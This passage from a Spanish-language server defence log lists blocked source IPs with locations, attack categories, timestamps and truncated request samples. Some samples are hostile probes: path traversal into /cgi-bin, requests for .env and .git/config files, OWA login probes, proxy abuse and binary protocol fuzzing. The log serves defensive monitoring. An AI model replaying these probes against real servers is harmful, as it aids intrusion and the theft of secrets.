| 73 | The Netherlands (Amsterdam) | `45.156.128.130` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 12:15:10` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 74 | India (Chennai) | `117.252.67.141` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 10:21:39` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 75 | United States (Boydton) | `172.172.161.242` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 10:18:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 76 | United States (Los Angeles) | `172.235.41.110` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 10:17:35` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 77 | United States (Des Moines) | `20.29.52.191` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 10:15:28` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 78 | Brazil (Moema) | `168.90.60.241` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 10:01:13` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 79 | United States (Chicago) | `45.156.129.215` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 09:59:53` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | United States (Los Angeles) | `96.44.162.52` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 09:00:40` | 1 | `GET /meta HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 81 | China (Shenzhen) | `94.231.206.106` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 08:36:14` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 82 | United States (San Antonio) | `40.124.186.184` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 08:03:15` | 1 | `GET /owa/auth/logon.aspx HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 83 | United States (Los Angeles) | `172.236.228.220` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 07:52:27` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Los Angeles) | `172.239.64.86` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 07:25:21` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 85 | United States (Des Moines) | `20.118.203.54` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 06:03:50` | 1 | `GET /portal/redlion HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 86 | United States (Pleasanton) | `65.49.1.152` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-20 03:29:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 87 | Germany (Frankfurt am Main) | `85.215.210.122` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 03:13:57` | 1 | `GET /auth/js/login.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | United States (Santa Clara) | `147.185.133.39` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 02:56:26` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 89 | Belgium (Brussels) | `34.77.75.1` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-20 02:28:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 90 | United States (Phoenix) | `4.148.240.217` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-20 01:45:34` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-19 (160 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | Germany (Berlin) | `81.171.72.93` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-19 21:57:17` | 63 | `HEAD / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 2 | Germany (Frankfurt) | `34.179.151.39` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-19 03:22:38` | 45 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | United States (Los Angeles) | `118.193.77.102` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 00:30:17` | 41 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | France (Paris) | `81.171.72.135` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-19 21:57:17` | 31 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | Netherlands (Groningen) | `35.214.224.194` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 11:19:09` | 8 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | United States (Ann Arbor) | `66.132.172.45` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 11:02:54` | 6 | `\x16\x03\x01\x05\xBA\x01\x00\x05\xB6\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 7 | Singapore (Singapore) | `206.189.93.41` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-19 01:15:58` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 8 | United States (North Charleston) | `162.216.149.250` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 00:30:41` | 6 | `\x00\x00\x001\xFFSMBr\x00\x00\x00\x00\x18Eh\x...` | Bloqueado (`DROP` + `444`) |
| 9 | United Kingdom (Manchester) | `185.247.137.88` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 20:26:01` | 4 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 10 | Russia (Moscow) | `176.120.22.147` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 13:24:06` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | United Kingdom (Leeds) | `87.236.176.242` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:20:07` | 4 | `\x12\x01\x00\x1A\x00\x00\x00\x00\x00\x00\x0B\...` | Bloqueado (`DROP` + `444`) |
| 12 | United Kingdom (Manchester) | `185.247.137.219` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 12:13:00` | 4 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 13 | Germany (Frankfurt am Main) | `165.232.73.237` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 10:42:25` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | United States (Ann Arbor) | `66.132.172.190` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-19 10:03:41` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | Netherlands (Groningen) | `35.214.246.11` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 08:58:32` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | Netherlands (Groningen) | `35.214.218.11` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 08:36:57` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 17 | Netherlands (Groningen) | `34.1.255.81` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 08:22:59` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | Germany (Frankfurt am Main) | `47.91.72.158` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 18:47:14` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | China (Hangzhou) | `218.244.143.162` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-19 12:44:15` | 3 | `POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/....` | Bloqueado (`DROP` + `444`) |
| 20 | United Kingdom (Manchester) | `185.247.137.247` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:18:08` | 3 | `\x00x\x00\x00\x01\x00\x00\x00\x01@\x01,\x00\x...` | Bloqueado (`DROP` + `444`) |
| 21 | United Kingdom (Leeds) | `87.236.176.236` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 12:16:53` | 3 | `7\x00\x00\x00\xC3MZt\x00\x00\x00\x00\xD4\x07\...` | Bloqueado (`DROP` + `444`) |
| 22 | United Kingdom (Leeds) | `87.236.176.220` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:16:29` | 3 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 23 | United Kingdom (Manchester) | `185.247.137.251` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:14:52` | 3 | `\x00\x0E8\xAB\xA0\xFEg,\x9A\xAC\x8A\x00\x00\x...` | Bloqueado (`DROP` + `444`) |
| 24 | United Kingdom (Leeds) | `87.236.176.238` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-19 12:13:30` | 3 | `\x05\x01\x00` | Bloqueado (`DROP` + `444`) |
| 25 | Netherlands (Groningen) | `34.3.90.152` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 11:53:42` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 26 | France (Wattrelos) | `145.239.161.191` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 11:43:31` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 27 | Netherlands (Groningen) | `34.1.224.5` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 11:32:41` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 28 | United States (Council Bluffs) | `34.63.9.229` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 23:49:09` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 29 | Canada (Toronto) | `165.227.47.218` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 23:29:41` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 30 | France (Lauterbourg) | `185.182.184.26` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-19 19:16:00` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | France (Gravelines) | `85.217.140.15` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 17:06:11` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 32 | The Netherlands (Eygelshoven) | `45.74.28.173` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 15:40:10` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | The Netherlands (Amsterdam) | `31.14.32.4` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 15:02:07` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | United States (Council Bluffs) | `34.172.14.4` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 14:44:10` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | United States (Council Bluffs) | `136.65.1.232` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 14:07:55` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | Germany (Berlin) | `212.201.100.171` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 13:14:06` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | United Kingdom (London) | `172.237.124.154` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:36:26` | 2 | `\x16\x03\x01\x02\x00\x01\x00\x01\xFC\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 38 | United Kingdom (Leeds) | `195.96.139.223` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-19 12:23:24` | 2 | `CONNECT` | Bloqueado (`DROP` + `444`) |
| 39 | United Kingdom (Manchester) | `185.247.137.248` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:21:54` | 2 | `\x16\x03\x01\x01` | Bloqueado (`DROP` + `444`) |
| 40 | United Kingdom (Leeds) | `195.96.139.224` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:20:09` | 2 | `stats` | Bloqueado (`DROP` + `444`) |
| 41 | United Kingdom (Leeds) | `195.96.139.237` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:19:07` | 2 | `\x00\x00\x001\xFFSMBr\x00\x00\x00\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 42 | United Kingdom (Leeds) | `195.96.139.253` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:18:23` | 2 | `\x13/multistream/1.0.0` | Bloqueado (`DROP` + `444`) |
| 43 | United Kingdom (Leeds) | `87.236.176.218` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-19 12:17:30` | 2 | `\x03\x00\x00,'\xE0\x00\x00\x00\x00\x00Cookie:...` | Bloqueado (`DROP` + `444`) |
| 44 | United Kingdom (Leeds) | `195.96.139.221` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:17:23` | 2 | `0\x0C\x02\x01\x01'\x07\x02\x01\x03\x04\x00\x8...` | Bloqueado (`DROP` + `444`) |
| 45 | United Kingdom (Manchester) | `185.247.137.243` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:17:15` | 2 | `\x80\x00\x00(3\xC6\x85\x94\x00\x00\x00\x00\x0...` | Bloqueado (`DROP` + `444`) |
| 46 | United Kingdom (Leeds) | `195.96.139.245` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-19 12:17:00` | 2 | `\x05\x01\x00` | Bloqueado (`DROP` + `444`) |
| 47 | United Kingdom (Leeds) | `195.96.139.226` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:16:44` | 2 | `\x05\x00\x0B\x03\x10\x00\x00\x00H\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 48 | United Kingdom (Leeds) | `195.96.139.241` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:16:07` | 2 | `\x10\x12\x00\x04MQTT\x05\x02\x00<\x05\x11\x00...` | Bloqueado (`DROP` + `444`) |
| 49 | United Kingdom (Leeds) | `87.236.176.252` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:15:37` | 2 | `\x00\x00\x001\xFFSMBr\x00\x00\x00\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 50 | United Kingdom (Leeds) | `195.96.139.242` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:13:15` | 2 | `\x05\x00\x0B\x03\x10\x00\x00\x00H\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 51 | United States (Los Angeles) | `172.236.228.245` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 11:39:27` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | The Netherlands (Amsterdam) | `86.54.31.38` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 10:55:17` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | United States (Cedar Knolls) | `45.79.149.50` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 09:08:05` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | United States (Clifton) | `161.35.190.246` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 07:40:43` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | The Netherlands (Amsterdam) | `45.153.34.230` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-19 07:16:23` | 2 | `GET http://ip-api.com/json/?fields=status,que...` | Bloqueado (`DROP` + `444`) |
| 56 | United States (Santa Clara) | `147.185.132.120` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 02:57:41` | 2 | `\x16\x03\x01\x00\xCA\x01\x00\x00\xC6\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 57 | Slovenia (Ljubljana) | `102.220.163.241` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-19 01:31:55` | 2 | `GET /.env HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | United States (Council Bluffs) | `34.133.217.231` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 00:40:55` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | Taiwan (Taichung) | `111.253.199.151` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 00:15:23` | 2 | `i` | Bloqueado (`DROP` + `444`) |
| 60 | Hong Kong (Hong Kong) | `172.110.223.81` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 23:59:05` | 1 | `POST /%2577eb%2575i_%2577sma_Http HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | Belgium (Brussels) | `35.205.109.208` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 23:37:29` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | United States (San Antonio) | `40.124.185.219` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 23:14:59` | 1 | `GET /druid/index.html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 63 | Lithuania (Kaunas) | `194.165.16.21` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 22:03:55` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 64 | China (Guangzhou) | `112.46.215.96` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 21:27:51` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | United States (North Bergen) | `64.227.3.92` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 21:15:50` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | United States (Des Moines) | `20.46.224.127` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 20:45:12` | 1 | `POST / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 67 | United States (Phoenix) | `20.14.88.130` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-19 20:37:52` | 1 | `GET /owa/auth/logon.aspx HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | United States (Santa Clara) | `205.210.31.27` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 20:32:42` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | United Kingdom (City of London) | `185.216.145.169` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 20:30:21` | 1 | `<?xml version='1.0'?><stream:stream to='scan....` | Bloqueado (`DROP` + `444`) |
| 70 | United Kingdom (City of London) | `5.226.140.47` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 20:30:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 71 | United Kingdom (London) | `213.166.84.45` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 20:30:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 72 | United Kingdom (City of London) | `5.226.140.21` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 20:30:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 73 | United Kingdom (City of London) | `89.37.172.143` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 20:30:20` | 1 | `<?xml version='1.0'?><stream:stream to='scan....` | Bloqueado (`DROP` + `444`) |
| 74 | United Kingdom (Leeds) | `87.236.176.77` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 20:25:45` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 75 | The Netherlands (Amsterdam) | `45.156.128.126` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 19:20:22` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 76 | France (Paris) | `212.129.34.236` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 18:19:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 77 | United States (Dallas) | `109.105.210.40` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 18:11:27` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 78 | United States (Dallas) | `109.105.210.39` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 18:11:19` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 79 | Türkiye (Istanbul) | `185.226.93.242` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-19 17:15:33` | 1 | `GET /login HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | United States (Santa Clara) | `205.210.31.22` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 17:10:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 81 | United States (Boydton) | `172.174.243.15` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 16:57:12` | 1 | `POST /mcp HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 82 | France (Gravelines) | `85.217.140.44` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 16:49:10` | 1 | `` | Bloqueado (`DROP` + `444`) |
| 83 | United States (Los Angeles) | `109.105.209.55` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 16:45:05` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Los Angeles) | `109.105.209.52` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 16:45:04` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 85 | United States (Boydton) | `48.217.64.95` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-19 16:40:06` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 86 | Turkey (Istanbul) | `37.221.79.128` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 15:34:23` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 87 | The Netherlands (Amsterdam) | `185.242.226.102` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 14:47:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | United States (Ashburn) | `52.90.88.78` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 13:25:11` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 89 | United States (Ashburn) | `13.218.20.73` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 13:25:08` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 90 | United States (Ashburn) | `52.91.60.1` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 13:24:54` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 91 | Belgium (Brussels) | `34.38.65.98` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-19 12:48:29` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 92 | France (Roubaix) | `91.196.152.87` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:27:37` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 93 | France (Roubaix) | `91.196.152.81` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:27:33` | 1 | `\x16\x03\x03\x02'\x01\x00\x02\x5C\x03\x03\xD8...` | Bloqueado (`DROP` + `444`) |
| 94 | United Kingdom (Leeds) | `195.96.139.238` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:25:23` | 1 | `\x16\x03\x01\x01` | Bloqueado (`DROP` + `444`) |
| 95 | United Kingdom (Leeds) | `87.236.176.229` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:24:55` | 1 | `\xFB\x01` | Bloqueado (`DROP` + `444`) |
| 96 | United Kingdom (Leeds) | `195.96.139.248` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:23:54` | 1 | `l\x00\x0B\x00\x00\x00\x00\x00\x00\x00\x00\x00` | Bloqueado (`DROP` + `444`) |
| 97 | United Kingdom (Leeds) | `195.96.139.225` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:23:39` | 1 | `stats` | Bloqueado (`DROP` + `444`) |
| 98 | United Kingdom (Leeds) | `87.236.176.226` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:23:09` | 1 | `\x01\x00\x00\x00\x00\xCD\x00\x01\x00\x00ANY-S...` | Bloqueado (`DROP` + `444`) |
| 99 | United Kingdom (Manchester) | `185.247.137.227` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:22:08` | 1 | `fox a 1 -1 fox hello` | Bloqueado (`DROP` + `444`) |
| 100 | United Kingdom (Leeds) | `87.236.176.227` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:21:40` | 1 | `1\x9Ee\x00\x0E\x00/00IDED` | Bloqueado (`DROP` + `444`) |
| 101 | United Kingdom (Leeds) | `87.236.176.225` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:21:38` | 1 | `\x00x\x00\x00\x01\x00\x00\x00\x01@\x01,\x00\x...` | Bloqueado (`DROP` + `444`) |
| 102 | United Kingdom (Leeds) | `195.96.139.243` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:21:25` | 1 | `\xFB\x01` | Bloqueado (`DROP` + `444`) |
| 103 | United Kingdom (Leeds) | `87.236.176.233` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-19 12:21:23` | 1 | `.n\x00\x00\x00\x05\x01+\x0E\x01\x00` | Bloqueado (`DROP` + `444`) |
| 104 | United Kingdom (Leeds) | `195.96.139.247` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-19 12:21:08` | 1 | `<?xml version='1.0'?><stream:stream version='...` | Bloqueado (`DROP` + `444`) |
| 105 | United Kingdom (Leeds) | `195.96.139.236` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:20:38` | 1 | `\x01\x00\x00\x00\x01` | Bloqueado (`DROP` + `444`) |
| 106 | United Kingdom (Leeds) | `195.96.139.250` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:20:24` | 1 | `l\x00\x0B\x00\x00\x00\x00\x00\x00\x00\x00\x00` | Bloqueado (`DROP` + `444`) |
| 107 | United Kingdom (Leeds) | `87.236.176.240` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:19:39` | 1 | `\x01\x00\x00\x00\x00\xCD\x00\x01\x00\x00ANY-S...` | Bloqueado (`DROP` + `444`) |
| 108 | United Kingdom (Manchester) | `185.247.137.240` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:19:37` | 1 | `\x10\x12\x00\x04MQTT\x05\x02\x00<\x05\x11\x00...` | Bloqueado (`DROP` + `444`) |
| 109 | United Kingdom (Leeds) | `87.236.176.219` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-19 12:19:24` | 1 | `\x002\xD0\x01\x00\x01\x00,\x10A\x00\x04\x11^\...` | Bloqueado (`DROP` + `444`) |
